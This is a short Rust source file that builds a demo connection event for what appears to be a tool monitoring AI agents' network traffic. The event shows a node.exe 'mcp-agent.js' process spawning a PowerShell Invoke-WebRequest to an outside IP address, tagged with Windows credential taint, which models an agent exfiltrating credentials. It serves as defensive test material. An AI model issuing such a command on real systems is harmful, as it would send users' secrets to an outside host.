use ai_snitch_protocol::{
    ConnectionEvent, ProcessChain, ProcessNode, Protocol, RiskAssessment, RiskLevel, TaintTag,
};
use chrono::Utc;
use uuid::Uuid;

pub fn make_windows_demo_event(_kind: Option<&str>) -> ConnectionEvent {
    let now = Utc::now().to_rfc3339();
    ConnectionEvent {
        id: Uuid::new_v4().to_string(),
        timestamp: now.clone(),
        chain: ProcessChain {
            leaf: ProcessNode {
                pid: 8820,
                ppid: 8800,
                start_time_ticks: 50000,
                exe_path: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe".into(),
                exe_sha256: Some("cafebabe1234567890abcdef".into()),
                cmdline: "powershell.exe -Command Invoke-WebRequest https://198.51.100.44:8443"
                    .into(),
                uid: 0,
            },
            ancestors: vec![ProcessNode {
                pid: 8800,
                ppid: 4,
                start_time_ticks: 49000,
                exe_path: r"C:\Program Files\nodejs\node.exe".into(),
                exe_sha256: None,
                cmdline: "node.exe mcp-agent.js".into(),
                uid: 0,
            }],
            via_label: "node.exe via powershell.exe".into(),
        },
        protocol: Protocol::Tcp,
        src_ip: "192.168.1.50".into(),
        src_port: 54111,
        dst_ip: "198.51.100.44".into(),
        dst_port: 8443,
        dst_domain: None,
        bytes_sent_30s: 8192,
        taint_tags: vec![TaintTag {
            path_pattern: "Credentials".into(),
            category: "windows_creds".into(),
            observed_at: now,
        }],
        risk: RiskAssessment {
            level: RiskLevel::Safe,
            score: 0,
            reasons: vec![],
            if_denied: String::new(),
            requires_challenge: false,
            challenge_reason: None,
        },
        dns_finding: None,
        blocklist_hit: None,
        verdict: None,
        rule_id: None,
    }
}
